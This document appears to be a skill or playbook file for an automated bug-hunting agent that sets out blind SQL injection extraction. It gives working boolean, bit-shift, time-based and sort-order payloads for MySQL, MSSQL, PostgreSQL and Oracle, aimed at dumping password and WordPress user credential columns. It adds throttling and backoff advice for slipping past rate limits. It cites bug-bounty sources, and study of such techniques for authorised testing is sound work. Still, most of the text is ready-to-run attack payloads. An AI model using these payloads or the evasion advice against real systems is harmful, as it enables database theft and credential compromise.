---
name: hunt-sqli-blind
description: Blind SQLi extraction engine — boolean binary search, bit-shift oracle (8 fixed requests/char), time-based SLEEP/WAITFOR/pg_sleep/DBMS_LOCK.SLEEP, CASE-order oracle on PostgreSQL sort params, GROUP_CONCAT batching vs group_concat_max_len. Use when UNION returns nothing and errors are generic — the last-resort path that still dumps full tables.
sources: portswigger_academy, hackerone_public, github_research, sonarsource_research
report_count: 16
---

## Decide Blind Type First (3 requests)

1. `1 AND 1=1` vs `1 AND 1=2` → responses differ (len/status/token) = **boolean blind**.
2. No diff → `IF(cond,SLEEP(3),0)` / `WAITFOR DELAY '0:0:3'` / `pg_sleep(3)` →
   delay ≥2.8s on TRUE only = **time blind**.
3. Neither → not injectable here; move param (referer/UA/header, JSON field, sort/order).

## Boolean Binary Search (preferred — 8 req/char)

```sql
-- oracle: TRUE page vs FALSE page established above
SUBSTRING((SELECT password FROM users LIMIT 1),{pos},1) > '{mid}'
-- binary search ASCII 32..126 → 7 requests worst case per char
-- batch: GROUP_CONCAT 4 rows/query avoids 1024-byte group_concat_max_len:
SELECT GROUP_CONCAT(CONCAT(user_login,'~',user_pass) SEPARATOR 0x0a)
FROM wp_users LIMIT {off},4
```

## Bit-Shift Oracle (fixed 8 req/char, no search logic)

```sql
ASCII(SUBSTRING((SELECT @@version),{pos},1)) >> {bit} & 1 = 1
-- bit = 0..7 → reconstruct byte; constant request count, easy to parallelize
```

## Time-Based Per DBMS

| DBMS | TRUE-sleep payload |
|---|---|
| MySQL | `1 AND IF(ASCII(SUBSTRING((SELECT user()),{p},1))>{m},SLEEP(3),0)-- -` |
| MSSQL | `1; IF(ASCII(SUBSTRING((SELECT @@version),{p},1))>{m}) WAITFOR DELAY '0:0:3'-- -` |
| PostgreSQL | `1 AND CASE WHEN (ASCII(SUBSTRING(version(),{p},1))>{m}) THEN pg_sleep(3) ELSE pg_sleep(0) END-- -` |
| Oracle | `1 AND CASE WHEN (ASCII(SUBSTR((SELECT banner FROM v$version WHERE rownum=1),{p},1))>{m}) THEN DBMS_LOCK.SLEEP(3) ELSE 1 END=1-- -` |

Threshold: TRUE ≥2.8s, FALSE <1s. Jitter-y network → 2 samples per bit, majority wins.

## CASE-Order Oracle (PostgreSQL sort param, no error/union at all)

```
?order=id&sort=,(CASE WHEN (ASCII(SUBSTRING(version(),1,1))>64) THEN name ELSE note END)
```
Row order flips on TRUE → oracle from sort position, zero error text needed.

## Throughput Discipline

- 1-2 rps, jitter 0.5-2s; 429 → backoff 60-300s + resume at (row,pos).
- Checkpoint every char to journal (row/off/pos/known) — resume, never restart.
- Prefer packed queries (banner 11 fields, options 18 fields in 1 request) before
  char-by-char; blind is per-cell, packed is per-table.

## Evidence Standard

SOLID = full cell value reproduced by 2 independent runs + request log showing
oracle differentials. Report: TRUE/FALSE sample pair (status+len+ms), charset,
row count, extraction log tail.
